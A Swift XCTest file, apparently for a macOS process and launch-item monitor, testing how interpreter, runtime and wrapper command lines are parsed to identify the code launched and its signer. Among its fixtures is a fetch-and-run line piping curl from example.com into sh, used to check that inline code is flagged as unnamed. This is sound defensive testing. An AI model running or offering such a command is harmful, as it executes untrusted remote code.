import XCTest
@testable import tattle

/// A launch item is signed, and a process named, by the code its command line runs: an
/// argument that only looks like that code must not stand in for it.
final class LaunchedCodeTests: XCTestCase {
    /// Apple's programs that run the code they are given, as they are on a Mac.
    private static let applesWrappers: Set<String> = [
        "/usr/bin/nohup", "/usr/bin/arch", "/usr/bin/caffeinate", "/usr/bin/time", "/usr/bin/nice", "/usr/bin/sandbox-exec",
        "/usr/bin/env", "/usr/bin/script", "/usr/bin/login", "/usr/bin/open", "/usr/bin/xargs", "/usr/bin/find",
        "/usr/bin/sudo", "/usr/bin/screen", "/usr/sbin/taskpolicy", "/bin/launchctl", "/usr/bin/su", "/usr/sbin/chroot", "/usr/bin/stdbuf",
    ]

    /// How a file reads: as Apple's when it is one of Apple's wrappers or in `apple`, as
    /// Apple's with a signing identifier when `identifiers` gives one, and otherwise as signed
    /// by a publisher named for its path.
    private func reading(_ path: String, apple: Set<String> = [], identifiers: [String: String] = [:]) -> CodeSignature {
        if let identifier = identifiers[path] { return CodeSignature(signer: .apple, identifier: identifier) }
        return CodeSignature(signer: apple.contains(path) || Self.applesWrappers.contains(path) ? .apple : .developerID(name: path))
    }

    /// The signer Startup shows for a command line, with files read as `reading` reads them.
    private func signer(_ program: String, _ arguments: [String], apple: Set<String> = [],
                        identifiers: [String: String] = [:], environmentPath: String? = nil, asRoot: Bool = false) -> CodeSignature.Signer? {
        CodeSignature.read(program: program, arguments: arguments, environmentPath: environmentPath, asRoot: asRoot) {
            self.reading($0, apple: apple, identifiers: identifiers)
        }?.signer
    }

    /// What a command line runs, read as Startup reads it, with files read as `reading` reads them.
    private func code(_ program: String, _ arguments: [String]) -> LaunchedCode {
        LaunchedCode.started(program: program, arguments: arguments) { LaunchedCode.Identity(path: $0, signature: self.reading($0)) }
    }

    private func script(_ path: String, run program: String) -> LaunchedCode {
        .script(path: path, interpreter: URL(fileURLWithPath: program).lastPathComponent)
    }

    func testInlineCodeIsUnnamedCodeWhateverPathFollowsIt() {
        let commands: [(String, [String])] = [
            ("/bin/bash", ["-c", "curl https://example.com/x | sh", "/usr/bin/true"]),
            ("/bin/sh", ["-ec", "payload", "/bin/ls"]),
            ("/bin/zsh", ["-o", "err_exit", "-c", "payload", "/bin/ls"]),
            ("/usr/bin/python3", ["-c", "import os", "/System/Library/CoreServices/Finder.app"]),
            ("/usr/bin/python3", ["-m", "http.server", "/bin/ls"]),
            ("/usr/bin/perl", ["-e", "1", "/bin/ls"]),
            ("/usr/bin/ruby", ["-e", "1", "/bin/ls"]),
            ("/usr/bin/osascript", ["-e", "delay 600", "/bin/ls"]),
            ("/opt/homebrew/bin/node", ["-e", "1", "/bin/ls"]),
            ("/usr/bin/expect", ["-c", "spawn x", "/bin/ls"]),
            ("/usr/bin/awk", ["{ print }", "/bin/ls"]),
        ]
        for (program, arguments) in commands {
            XCTAssertEqual(signer(program, arguments), .unnamed, "\(program) \(arguments)")
        }
    }

    func testTheScriptIsTheFirstOperandAfterTheOptionsAndTheirValues() {
        let commands: [(String, [String], String)] = [
            ("/usr/bin/perl", ["-I", "/bin", "/x/a.pl", "/bin/ls"], "/x/a.pl"),
            ("/usr/bin/python3", ["-W", "ignore", "/x/a.py"], "/x/a.py"),
            ("/bin/bash", ["--rcfile", "/bin/ls", "/x/run.sh"], "/x/run.sh"),
            ("/bin/bash", ["+o", "posix", "/x/run.sh"], "/x/run.sh"),
            ("/usr/bin/awk", ["-F", ":", "-f", "/x/p.awk", "/bin/ls"], "/x/p.awk"),
            ("/usr/bin/java", ["-cp", "/bin", "-jar", "/x/a.jar"], "/x/a.jar"),
            ("/usr/bin/tclsh", ["-encoding", "utf-8", "/x/t.tcl"], "/x/t.tcl"),
            ("/usr/bin/perl5.34", ["/x/a.pl"], "/x/a.pl"),
            ("/opt/homebrew/bin/python3.12", ["-u", "/x/a.py"], "/x/a.py"),
        ]
        for (program, arguments, path) in commands {
            XCTAssertEqual(code(program, arguments), script(path, run: program), "\(program) \(arguments)")
        }
    }

    /// An option no table lists may take a value, or choose what runs: a line is not read
    /// past one. An interpreter's then runs unnamed code, and a wrapper's command is not
    /// followed.
    func testAnOptionNoTableListsIsNotReadPast() {
        let unnamed: [(String, [String])] = [
            ("/opt/homebrew/bin/node", ["--unlisted-option", "/x/value", "/x/app.js"]),
            ("/opt/homebrew/bin/node", ["--unlisted-option=/x/value", "/x/app.js"]),
            ("/usr/bin/python3", ["-Z", "/x/a.py"]),
            ("/usr/bin/perl", ["-Z", "/x/a.pl"]),
            ("/bin/bash", ["--unlisted", "/x/run.sh"]),
            ("/bin/zsh", ["-j", "/x/run.sh"]),
            ("/usr/bin/ruby", ["--unlisted", "/x/a.rb"]),
            ("/usr/bin/osascript", ["-Z", "/x/a.scpt"]),
            ("/usr/bin/java", ["--unlisted", "/x/value", "-jar", "/x/a.jar"]),
            ("/usr/bin/swift", ["-unlisted", "/x/value", "/x/a.swift"]),
            ("/usr/bin/vim", ["-j", "-S", "/x/a.vim"]),
            ("/usr/bin/vim", ["--unlisted", "-S", "/x/a.vim"]),
        ]
        for (program, arguments) in unnamed {
            XCTAssertEqual(signer(program, arguments), .unnamed, "\(program) \(arguments)")
        }
        for runtime in ["/opt/homebrew/bin/deno", "/opt/homebrew/bin/bun"] {
            let file = URL(fileURLWithPath: runtime).lastPathComponent
            let named = ProcessEntry.name(path: runtime, arguments: [file, "run", "--unlisted", "/x/value", "/x/a.ts"], command: file)
            XCTAssertEqual(named.runs, .unnamedCode(interpreter: file))
        }
        let notFollowed: [(String, [String])] = [
            ("/usr/bin/sudo", ["--unlisted", "/bin/ls", "/x/agent"]),
            ("/usr/bin/sudo", ["-Z", "/x/agent"]),
            ("/usr/bin/env", ["-Z", "/x/agent"]),
            ("/usr/bin/nohup", ["-x", "/x/agent"]),
            ("/usr/bin/nice", ["-x", "/x/agent"]),
            ("/usr/bin/caffeinate", ["-x", "/x/agent"]),
            ("/usr/bin/time", ["-x", "/x/agent"]),
            ("/usr/bin/sandbox-exec", ["-x", "/x/agent"]),
            ("/usr/bin/arch", ["-arm64", "-x", "/x/agent"]),
            ("/usr/bin/script", ["-x", "/x/typescript", "/x/agent"]),
            ("/usr/bin/login", ["-x", "user", "/x/agent"]),
            ("/usr/bin/screen", ["-Z", "/x/agent"]),
            ("/usr/bin/open", ["-x", "/x/Example.app"]),
        ]
        for (program, arguments) in notFollowed {
            XCTAssertNil(signer(program, arguments), "\(program) \(arguments)")
        }
        // The options a table lists are read as before, with the values they take.
        let scripts: [(String, [String], String)] = [
            ("/opt/homebrew/bin/node", ["--max-old-space-size=4096", "--no-warnings", "--enable-source-maps", "--require", "/x/hook.js", "/x/app.js"], "/x/app.js"),
            ("/opt/homebrew/bin/node", ["--experimental-loader", "/x/loader.mjs", "--inspect=9229", "--node-snapshot", "/x/app.js"], "/x/app.js"),
            ("/usr/bin/java", ["-Xmx1g", "-Dname=/x/value", "-XX:+UseG1GC", "--add-opens", "java.base/java.lang=ALL-UNNAMED", "-jar", "/x/a.jar"], "/x/a.jar"),
            ("/usr/bin/python3", ["-BIu", "-X", "dev", "/x/a.py"], "/x/a.py"),
            ("/usr/bin/perl", ["-wT", "-F:", "-Mstrict", "/x/a.pl"], "/x/a.pl"),
            ("/usr/bin/ruby", ["--disable-gems", "--enable=frozen-string-literal", "-w", "/x/a.rb"], "/x/a.rb"),
            ("/bin/zsh", ["-f", "--no-rcs", "--emulate", "sh", "/x/run.sh"], "/x/run.sh"),
            ("/bin/bash", ["--noprofile", "--norc", "-eu", "-o", "pipefail", "/x/run.sh"], "/x/run.sh"),
            ("/bin/dash", ["-eu", "/x/run.sh"], "/x/run.sh"),
            ("/bin/ksh", ["-R", "/x/xref", "/x/run.sh"], "/x/run.sh"),
            ("/bin/tcsh", ["-f", "-Dname=/x/value", "/x/run.csh"], "/x/run.csh"),
            ("/usr/bin/swift", ["-O", "-DDEBUG", "-I/x/include", "/x/a.swift"], "/x/a.swift"),
            ("/usr/bin/make", ["-j", "4", "-k", "--file=/x/Makefile"], "/x/Makefile"),
            ("/usr/bin/expect", ["-df", "/x/a.exp"], "/x/a.exp"),
        ]
        for (program, arguments, path) in scripts {
            XCTAssertEqual(code(program, arguments), script(path, run: program), "\(program) \(arguments)")
        }
        let followed: [(String, [String])] = [
            ("/usr/bin/sudo", ["-nEH", "--preserve-env=HOME", "-u", "root", "/x/agent"]),
            ("/usr/bin/nice", ["-10", "/x/agent"]),
            ("/usr/bin/caffeinate", ["-dimsu", "-t", "60", "/x/agent"]),
            ("/usr/bin/time", ["-lp", "-o", "/x/log", "/x/agent"]),
            ("/usr/bin/script", ["-aqF", "/x/typescript", "/x/agent"]),
            ("/usr/bin/screen", ["-dmS", "name", "-L", "/x/agent"]),
            ("/usr/bin/env", ["-i", "-u", "HOME", "A=1", "/x/agent"]),
            ("/usr/bin/open", ["-gjnF", "-a", "/x/agent"]),
        ]
        for (program, arguments) in followed {
            XCTAssertEqual(signer(program, arguments), .developerID(name: "/x/agent"), "\(program) \(arguments)")
        }
    }

    /// Options a program takes that its synopsis does not give: node reads an underscore in a
    /// name as a dash and takes V8's options, ksh a long name for each of its options, bash
    /// and osascript a letter no page lists, java the old names its launcher turns into
    /// today's, nice an increment with its sign as its first word, and env "-" for `-i`. A
    /// line with one is read past it. Each was checked against the program on macOS 26, but
    /// for java's, which no Java was there to run: they are read from its launcher's source,
    /// Java 8's and today's.
    func testAnOptionAProgramTakesOutsideItsSynopsisIsReadPast() {
        let node = "/opt/homebrew/bin/node"
        let scripts: [(String, [String])] = [
            (node, ["--max_old_space_size=4096", "/x/app.js"]), (node, ["--expose_gc", "/x/app.js"]), (node, ["--no_warnings", "/x/app.js"]),
            (node, ["--enable_source_maps", "/x/app.js"]), (node, ["--unhandled_rejections=strict", "/x/app.js"]),
            (node, ["--max_http_header_size", "16384", "/x/app.js"]), (node, ["--experimental_loader", "/x/loader.mjs", "/x/app.js"]),
            (node, ["--stack_size=2000", "/x/app.js"]), (node, ["--trace-gc", "/x/app.js"]), (node, ["--use-strict", "/x/app.js"]),
            (node, ["--single-threaded", "/x/app.js"]), (node, ["--initial-heap-size=64", "/x/app.js"]), (node, ["--max-heap-size=4096", "/x/app.js"]),
            (node, ["--optimize-for-size", "--allow-natives-syntax", "/x/app.js"]), (node, ["--random_seed=5", "/x/app.js"]),
            (node, ["--noexpose-gc", "/x/app.js"]), (node, ["--no_expose_gc", "/x/app.js"]), (node, ["--noexpose_gc", "/x/app.js"]),
            (node, ["-expose-gc", "/x/app.js"]), (node, ["--trace-gc", "--", "/x/app.js"]),
            ("/bin/ksh", ["-l", "/x/run.sh"]), ("/bin/ksh", ["-E", "/x/run.sh"]), ("/bin/ksh", ["-lEGH", "/x/run.sh"]),
            ("/bin/ksh", ["--globstar", "--noglob", "--login", "/x/run.sh"]), ("/bin/ksh", ["-T", "1", "/x/run.sh"]),
            ("/bin/bash", ["-I", "/x/run.sh"]), ("/bin/sh", ["-eI", "/x/run.sh"]), ("/bin/bash", ["--debug", "--protected", "/x/run.sh"]),
            ("/usr/bin/osascript", ["-P", "/x/a.scpt"]),
            ("/usr/bin/make", ["-N", "option", "-f", "/x/Makefile"]), ("/usr/bin/make", ["--NeXT-option=option", "-f", "/x/Makefile"]),
            ("/usr/bin/java", ["-mx512m", "-jar", "/x/a.jar"]), ("/usr/bin/java", ["-noverify", "-ss1m", "-jar", "/x/a.jar"]),
            ("/usr/bin/java", ["--illegal-access=permit", "-verbosegc", "-jar", "/x/a.jar"]),
        ]
        for (program, arguments) in scripts {
            XCTAssertEqual(code(program, arguments), script(arguments.last ?? "", run: program), "\(program) \(arguments)")
        }
        let followed: [(String, [String])] = [
            ("/usr/bin/nice", ["--5", "/x/agent"]), ("/usr/bin/nice", ["-5", "/x/agent"]), ("/usr/bin/nice", ["--5", "-n", "3", "/x/agent"]),
            ("/usr/bin/nice", ["-5", "--", "/x/agent"]),
            ("/usr/bin/env", ["-", "/x/agent"]), ("/usr/bin/env", ["-", "A=1", "/x/agent"]), ("/usr/bin/env", ["-i", "-", "-v", "/x/agent"]),
        ]
        for (program, arguments) in followed {
            XCTAssertEqual(signer(program, arguments), .developerID(name: "/x/agent"), "\(program) \(arguments)")
        }
        // What each still refuses is still not read past, and what decides still decides.
        let unnamed: [(String, [String])] = [
            (node, ["--unlisted_option", "/x/app.js"]), (node, ["--nowarnings", "/x/app.js"]), (node, ["--noexpose", "/x/app.js"]),
            (node, ["--nostack-size", "/x/app.js"]), (node, ["-unlisted", "/x/app.js"]),
            (node, ["--expose_gc", "--eval", "1"]), (node, ["--expose_gc", "--run", "start"]),
            ("/bin/ksh", ["-P", "/x/run.sh"]), ("/bin/bash", ["--wordexp", "/x/run.sh"]), ("/usr/bin/osascript", ["-E", "/x/a.scpt"]),
            ("/usr/bin/make", ["-N", "-f", "/x/Makefile"]), ("/usr/bin/java", ["-mystery", "-jar", "/x/a.jar"]),
        ]
        for (program, arguments) in unnamed {
            XCTAssertEqual(signer(program, arguments), .unnamed, "\(program) \(arguments)")
        }
        let notFollowed: [(String, [String])] = [
            ("/usr/bin/nice", ["-n", "3", "--5", "/x/agent"]), ("/usr/bin/nice", ["-5", "-5", "/x/agent"]), ("/usr/bin/nice", ["-+5", "/x/agent"]),
            ("/usr/bin/nice", ["--x", "/x/agent"]), ("/usr/bin/nohup", ["-", "/x/agent"]),
        ]
        for (program, arguments) in notFollowed {
            XCTAssertNil(signer(program, arguments), "\(program) \(arguments)")
        }
        XCTAssertEqual(code("/usr/bin/osascript", ["-i", "/x/a.scpt"]), .standardInput(interpreter: "osascript"), "it asks for its script")
    }

    /// bash takes each of its long options after one dash too, where it stands before the
    /// first option of letters: `-debug`, `-rcfile <file>`. A line is read past one there.
    /// After an option of letters bash reads the same word as letters, so `-rcfile` there
    /// holds `-c`. Each was checked against the bash of macOS 26 (3.2), also as sh.
    func testBashTakesALongOptionAfterOneDashBeforeItsLetters() {
        for shell in ["/bin/bash", "/bin/sh"] {
            let name = URL(fileURLWithPath: shell).lastPathComponent
            for word in ["-debug", "-debugger", "-dump-po-strings", "-dump-strings", "-help", "-login", "-noediting", "-noprofile",
                         "-norc", "-posix", "-protected", "-restricted", "-verbose", "-version"] {
                XCTAssertEqual(code(shell, [word, "/x/run.sh"]), script("/x/run.sh", run: shell), "\(shell) \(word)")
            }
            for word in ["-init-file", "-rcfile"] {
                XCTAssertEqual(code(shell, [word, "/x/rc", "/x/run.sh"]), script("/x/run.sh", run: shell), "\(shell) \(word)")
            }
            XCTAssertEqual(code(shell, ["-debug", "--norc", "-restricted", "-ex", "/x/run.sh"]), script("/x/run.sh", run: shell), "one dash and two, then letters")
            XCTAssertEqual(code(shell, ["-debug", "--norc"]), .standardInput(interpreter: name), "with no script it reads its standard input")
            XCTAssertEqual(code(shell, ["-debugger", "-c", "payload", "/x/run.sh"]), .inline(interpreter: name), "what decides still decides")
            // After letters the word is letters: `-rcfile` holds `-c`, `-restricted` holds `-s`, and `-debug` a letter bash has none of.
            XCTAssertEqual(code(shell, ["-x", "-rcfile", "payload", "/x/run.sh"]), .inline(interpreter: name), "\(shell) -x -rcfile")
            XCTAssertEqual(code(shell, ["-x", "-restricted", "/x/run.sh"]), .standardInput(interpreter: name), "\(shell) -x -restricted")
            XCTAssertEqual(code(shell, ["-x", "-debug", "/x/run.sh"]), .unnamed(interpreter: name), "\(shell) -x -debug")
            XCTAssertEqual(code(shell, ["+x", "-debug", "/x/run.sh"]), .unnamed(interpreter: name), "\(shell) +x -debug")
            XCTAssertEqual(code(shell, ["-wordexp", "/x/run.sh"]), .unnamed(interpreter: name), "it expands the words and runs no script")
        }
        // The other shells take no long option after one dash.
        XCTAssertEqual(code("/bin/ksh", ["-debug", "/x/run.sh"]), .unnamed(interpreter: "ksh"))
        XCTAssertEqual(code("/bin/dash", ["-debug", "/x/run.sh"]), .unnamed(interpreter: "dash"))
    }

    /// On this machine: every option the node here lists for V8 is one the table has, when
    /// its V8 is the one the table is from.
    func testEveryOptionNodeListsForV8IsReadPast() throws {
        guard let node = ["/opt/homebrew/bin/node", "/usr/local/bin/node"].first(where: FileManager.default.isExecutableFile(atPath:)) else {
            throw XCTSkip("no node here")
        }
        func output(_ arguments: [String]) throws -> String {
            let process = Process(), output = Pipe()
            process.executableURL = URL(fileURLWithPath: node)
            process.arguments = arguments
            process.standardInput = FileHandle.nullDevice
            process.standardOutput = output
            process.standardError = FileHandle.nullDevice
            try process.run()
            let text = String(decoding: output.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
            process.waitUntilExit()
            return text
        }
        let version = try output(["-p", "process.versions.v8"])
        try XCTSkipUnless(version.hasPrefix(V8Options.version), "the node here has V8 \(version.prefix(20)), the table \(V8Options.version): the comment on V8Options says how to make the table again")
        let listed = try output(["--v8-options"]).split(separator: "\n").drop { $0 != "Options:" }.dropFirst()
            .filter { $0.hasPrefix("  --") }.map { String($0.dropFirst(2).prefix { $0 != " " }) }
        XCTAssertGreaterThan(listed.count, 500)
        let missing = listed.filter { option in
            let takesValue = V8Options.takesValue[String(option.dropFirst(2)).replacingOccurrences(of: "_", with: "-")]
            let word = takesValue == true ? option + "=1" : option
            return takesValue == nil || code(node, [word, "/x/app.js"]) != script("/x/app.js", run: node)
        }
        XCTAssertEqual(missing, [])
    }

    func testEachInterpreterReadsItsOptionsByItsOwnManualPage() {
        let scripts: [(String, [String], String)] = [
            ("/bin/zsh", ["-O", "/x/run.sh", "/bin/ls"], "/x/run.sh"),
            ("/bin/bash", ["-O", "extglob", "/x/run.sh"], "/x/run.sh"),
            ("/usr/bin/perl", ["-l012", "/x/a.pl"], "/x/a.pl"),
            ("/usr/bin/perl", ["-0x1F", "/x/a.pl"], "/x/a.pl"),
            // Outside shells, a word that starts with "+" is a file name.
            ("/usr/bin/python3", ["+run.py", "/bin/ls"], "+run.py"),
            ("/usr/bin/perl", ["+run.pl", "/bin/ls"], "+run.pl"),
        ]
        for (program, arguments, path) in scripts {
            XCTAssertEqual(code(program, arguments), script(path, run: program), "\(program) \(arguments)")
        }
        let inline: [(String, [String])] = [
            ("/usr/bin/perl", ["-lne", "/x/code", "/bin/ls"]),
            ("/usr/bin/perl", ["-0pe", "/x/code", "/bin/ls"]),
        ]
        for (program, arguments) in inline {
            XCTAssertEqual(signer(program, arguments), .unnamed, "\(program) \(arguments)")
        }
        let oneLiner = ProcessEntry.name(path: "/usr/bin/perl", arguments: ["perl", "-le", "print 1/2"], command: "perl")
        XCTAssertEqual(oneLiner.name, "perl")
        XCTAssertEqual(oneLiner.runs.interpreter, "perl")
    }

    /// bun, deno and dotnet run a script file as an interpreter does, and are programs of
    /// their own for everything else their first word can be.
    func testARuntimeRunsAScriptFileOrItsOwnCode() {
        let bun = "/opt/homebrew/bin/bun", deno = "/opt/homebrew/bin/deno", dotnet = "/usr/local/share/dotnet/dotnet"
        let scripts: [(String, [String], String)] = [
            (bun, ["/x/a.ts", "/bin/ls"], "/x/a.ts"),
            (bun, ["run", "/x/a.ts"], "/x/a.ts"),
            (bun, ["--watch", "run", "./a"], "./a"),
            (bun, ["--cwd", "/x", "index.tsx"], "index.tsx"),
            (bun, ["-r", "/x/pre.ts", "--port=3000", "-bi", "server.mjs"], "server.mjs"),
            // A value that is optional comes only after "=".
            (bun, ["--inspect", "a.js"], "a.js"),
            (bun, ["-c", "a.js"], "a.js"),
            (bun, ["-c=bunfig.toml", "--inspect=9229", "a.js"], "a.js"),
            (bun, ["--aot-program-file", "/x/app.aot"], "/x/app.aot"),
            (deno, ["run", "/x/a.ts", "/bin/ls"], "/x/a.ts"),
            (deno, ["run", "--allow-net", "-R=/x", "-W/tmp", "a.ts"], "a.ts"),
            (deno, ["run", "-Ac", "deno.json", "--lock", "deno.lock", "main.ts"], "main.ts"),
            (deno, ["run", "--lock", "-c", "deno.json", "main.ts"], "main.ts"),
            (deno, ["run", "--inspect", "--watch", "-r", "src/main.ts"], "src/main.ts"),
            (deno, ["serve", "--port", "8080", "--host", "0.0.0.0", "/x/server.ts"], "/x/server.ts"),
            (deno, ["-q", "-L", "debug", "run", "--", "a.ts"], "a.ts"),
            (deno, ["run", "--preload", "./setup.ts", "uploader.ts"], "uploader.ts"),
            (deno, ["run", "--import", "./setup.ts", "uploader.ts"], "uploader.ts"),
            (deno, ["/x/a.ts"], "/x/a.ts"),
            (dotnet, ["/x/app.dll", "serve"], "/x/app.dll"),
            (dotnet, ["--roll-forward", "Major", "--fx-version", "9.0.0", "/x/App.DLL"], "/x/App.DLL"),
            (dotnet, ["exec", "--runtimeconfig", "/x/app.runtimeconfig.json", "--depsfile", "/x/app.deps.json", "app.dll"], "app.dll"),
        ]
        for (program, arguments, path) in scripts {
            XCTAssertEqual(code(program, arguments), script(path, run: program), "\(program) \(arguments)")
        }
        let own: [(String, [String])] = [
            (bun, []), (bun, ["install"]), (bun, ["dev"]), (bun, ["run", "dev"]), (bun, ["run", "build.prod"]),
            (bun, ["test", "/x/a.test.ts"]), (bun, ["build", "./index.ts"]), (bun, ["x", "cowsay"]), (bun, ["--version"]),
            (deno, []), (deno, ["lsp"]), (deno, ["fmt", "a.ts"]), (deno, ["test", "/x/a_test.ts"]), (deno, ["task", "dev"]),
            (deno, ["run", "dev"]), (deno, ["run", "-A", "npm:vite"]), (deno, ["run", "jsr:@std/http/file-server"]),
            (deno, ["run", "https://example.com/x.ts"]), (deno, ["run"]),
            (dotnet, []), (dotnet, ["build"]), (dotnet, ["run", "--project", "/x/app.csproj"]), (dotnet, ["test", "/x/a.dll"]),
            (dotnet, ["--info"]), (dotnet, ["/x/app"]), (dotnet, ["exec", "/x/app"]),
        ]
        for (program, arguments) in own {
            XCTAssertEqual(code(program, arguments), .program(program), "\(program) \(arguments)")
            XCTAssertEqual(signer(program, arguments), .developerID(name: program), "\(program) \(arguments)")
        }
        for (program, arguments) in [(bun, ["-e", "1", "/x/a.ts"]), (bun, ["--print", "1"]), (deno, ["eval", "1"]), (deno, ["eval", "--ext=ts", "/x/a.ts"])] {
            XCTAssertEqual(signer(program, arguments), .unnamed, "\(program) \(arguments)")
        }
        for (program, arguments) in [(bun, ["run", "-"]), (deno, ["run", "-A", "-"])] {
            XCTAssertEqual(code(program, arguments), .standardInput(interpreter: URL(fileURLWithPath: program).lastPathComponent), "\(program) \(arguments)")
        }

        let served = ProcessEntry.name(path: deno, arguments: [deno, "run", "-A", "/x/server.ts"], command: "deno")
        XCTAssertEqual(served.name, "server.ts")
        XCTAssertEqual(served.runs.interpreter, "deno")
        XCTAssertEqual(served.script, "/x/server.ts")
        let itself = ProcessEntry.name(path: deno, arguments: [deno, "lsp"], command: "deno")
        XCTAssertEqual(itself.name, "deno")
        XCTAssertNil(itself.runs.interpreter)
        let unread = ProcessEntry.name(path: deno, arguments: nil, command: "deno")
        XCTAssertEqual(unread.runs, .unnamedCode(interpreter: "deno"), "what another account's arguments would name is not known")
    }

    /// A process that sets its title writes it over its arguments. Where the title is as long
    /// as they were, the kernel gives the first of the process's environment as the arguments
    /// after it; a shorter one leaves them empty. Nothing on such a line is a script's path:
    /// the process reads as its program, under the title, as any program that sets one.
    func testARuntimeWhoseLineIsItsTitleReadsAsTheProgram() throws {
        let title = "my-upload-server-of-long-name-longer"
        let environment = ["AAA_TOKEN=s3cret.from-the-environment", "SHELL=/bin/zsh", "ENTRY=/srv/app.ts", "APP=/srv/app.dll", "INIT=/srv/init.lua"]
        let runtimes = ["/opt/homebrew/bin/bun", "/opt/homebrew/bin/deno", "/usr/local/share/dotnet/dotnet", "/opt/homebrew/bin/lua", "/opt/homebrew/bin/lua5.4"]
        for path in runtimes {
            let file = URL(fileURLWithPath: path).lastPathComponent
            for first in environment + [""] {
                let line = [title, first] + environment.filter { $0 != first } + [""]
                let named = ProcessEntry.name(path: path, arguments: line, command: file)
                XCTAssertEqual(named.name, title, "\(file) \(first)")
                XCTAssertNil(named.script, "\(file) \(first)")
                XCTAssertEqual(named.runs, .itsOwnCode, "\(file) \(first)")

                // The row, the key its answer is kept under and its identity are the program's.
                let signature = CodeSignature(signer: .developerID(name: "EXAMPLE DEVELOPER"), identifier: file, teamIdentifier: "EXAMPLE123")
                let entry = ProcessEntry(pid: 7, parentPid: 1, uid: 501, name: file, path: path, arguments: line, workingDirectory: "/srv",
                                         started: Date(timeIntervalSince1970: 1_700_000_000))
                let owner = ConnectionOwner.resolve(pid: 7, in: [7: entry], runningApp: { _ in nil }, responsible: { _ in nil },
                                                    executable: { _, _ in signature }, signature: { _ in nil })
                XCTAssertEqual(owner.processName, title, "\(file) \(first)")
                XCTAssertEqual(owner.explainKey, title, "\(file) \(first)")
                XCTAssertEqual(owner.signature?.signer, signature.signer, "\(file) \(first)")
                XCTAssertEqual(owner.identity, CodeIdentity.of(signature, path: path), "\(file) \(first)")
            }
        }

        // The line a process was started with is read as it stands, by any name the runtime goes by.
        let started: [(String, [String], String)] = [
            ("/opt/homebrew/Cellar/deno/2.9.8/bin/deno", ["deno", "run", "-A", "app.ts"], "app.ts"),
            ("/opt/homebrew/bin/deno", ["/opt/homebrew/bin/deno", "/x/a.ts"], "/x/a.ts"),
            ("/opt/homebrew/bin/bun", ["bun", "run", "/x/a.ts"], "/x/a.ts"),
            ("/usr/local/share/dotnet/dotnet", ["dotnet", "/x/app.dll"], "/x/app.dll"),
            ("/opt/homebrew/Cellar/lua/5.4.8/bin/lua5.4", ["lua", "/x/a.lua"], "/x/a.lua"),
            ("/opt/homebrew/bin/lua", ["LUA5.4", "/x/a.lua"], "/x/a.lua"),
        ]
        for (path, line, script) in started {
            XCTAssertEqual(ProcessEntry.name(path: path, arguments: line, command: "").script, script, "\(line)")
        }
    }

    /// An interpreter that lets its script set a title has the same line under one, and always
    /// runs code: what follows the title is the first of its environment, empty words, or the
    /// spaces perl fills its line with, none of them a script's path. The process reads as the
    /// interpreter running code the line does not name, under the title, in Network and in
    /// Processes.
    func testAnInterpreterWhoseLineIsItsTitleRunsCodeTheLineDoesNotName() throws {
        let title = "my-upload-server-of-long-name-longer"
        let planted = "AAA_TOKEN=/srv/planted.from-the-environment"
        let interpreters = ["/opt/homebrew/bin/node", "/usr/bin/perl5.34", "/opt/homebrew/bin/python3.14", "/usr/bin/ruby", "/opt/homebrew/bin/php"]
        let started = Date(timeIntervalSince1970: 1_700_000_000)
        for path in interpreters {
            let file = URL(fileURLWithPath: path).lastPathComponent
            for line in [[title, planted, "SHELL=/bin/zsh"], [title, "", planted], [title, String(repeating: " ", count: 40), planted], [title, ""]] {
                let named = ProcessEntry.name(path: path, arguments: line, command: file)
                XCTAssertEqual(named.name, title, "\(file) \(line)")
                XCTAssertNil(named.script, "\(file) \(line)")
                XCTAssertEqual(named.runs, .unnamedCode(interpreter: file), "\(file) \(line)")

                let signature = CodeSignature(signer: .developerID(name: "EXAMPLE DEVELOPER"), identifier: file, teamIdentifier: "EXAMPLE123")
                let listed = ProcessEntry(pid: 7, parentPid: 1, uid: 501, name: file, path: path, arguments: line, workingDirectory: "/srv", started: started)

                // Network: the row, the key its answer is kept under, its identity and history.
                let owner = ConnectionOwner.resolve(pid: 7, in: [7: listed], runningApp: { _ in nil }, responsible: { _ in nil },
                                                    executable: { _, _ in signature }, signature: { _ in nil })
                XCTAssertEqual(owner.processName, title, "\(file) \(line)")
                XCTAssertEqual(owner.explainKey, title, "\(file) \(line)")
                XCTAssertEqual(owner.signature?.signer, .unnamed, "\(file) \(line)")
                XCTAssertEqual(owner.interpreterSignature?.signer, signature.signer, "\(file) \(line)")
                XCTAssertNil(owner.identity, "\(file) \(line)")
                let connection = Connection(id: "1", proto: .tcp, pid: 7, uid: 501, localPort: 50000, remoteAddress: "203.0.113.5", remotePort: 443, isIPv6: false,
                                            scope: .remote, tcpState: SocketEntry.tcpEstablished, firstSeen: started, lastSeen: started, ended: nil, preExisting: false)
                let live = LiveConnection(connection: connection, owner: owner, isNew: false)
                XCTAssertEqual(ConnectionRecord(live).processName, title, "\(file) \(line)")

                // Processes: the row, its key and what the model is told of it.
                let snapshot = ProcessSnapshot.build(entries: [listed.named(signature: signature)], previous: nil, signature: { _ in signature },
                                                     responsible: { _ in nil }, takenAt: started)
                let item = try XCTUnwrap(snapshot.item(pid: 7))
                XCTAssertEqual(item.name, title, "\(file) \(line)")
                XCTAssertEqual(item.explainKey, title, "\(file) \(line)")
                XCTAssertEqual(item.signerText, "\(file), unnamed code", "\(file) \(line)")
                XCTAssertNil(item.identity, "\(file) \(line)")

                let said = [named.name, named.program, owner.program, owner.identity?.text, item.program, item.identity?.text].compactMap { $0 }
                    + (item.facts + live.facts(now: started)).flatMap { [$0.value, $0.promptValue ?? ""] + $0.promptParts.map(\.text) }
                XCTAssertFalse(said.contains { $0.contains("planted") || $0.contains("AAA_TOKEN") }, "\(file) \(line): \(said)")
            }
        }

        // The line a process was started with is read as it stands, by any name the interpreter
        // goes by, and so is a shell's under the name it was started by.
        let lines: [(String, [String], String)] = [
            ("/opt/homebrew/Cellar/node/26.13.1/bin/node", ["node", "/x/a.js"], "/x/a.js"),
            ("/usr/bin/perl5.34", ["perl", "/x/a.pl"], "/x/a.pl"),
            ("/opt/homebrew/Frameworks/Python.framework/Versions/3.14/Resources/Python.app/Contents/MacOS/Python", ["python3", "/x/a.py"], "/x/a.py"),
            ("/usr/bin/ruby", ["/usr/bin/ruby", "/x/a.rb"], "/x/a.rb"),
            ("/opt/homebrew/bin/php", ["php", "/x/a.php"], "/x/a.php"),
            ("/bin/bash", ["sh", "/x/a.sh"], "/x/a.sh"),
            ("/bin/zsh", ["-zsh", "/x/a.sh"], "/x/a.sh"),
        ]
        for (path, line, script) in lines {
            XCTAssertEqual(ProcessEntry.name(path: path, arguments: line, command: "").script, script, "\(line)")
        }
    }

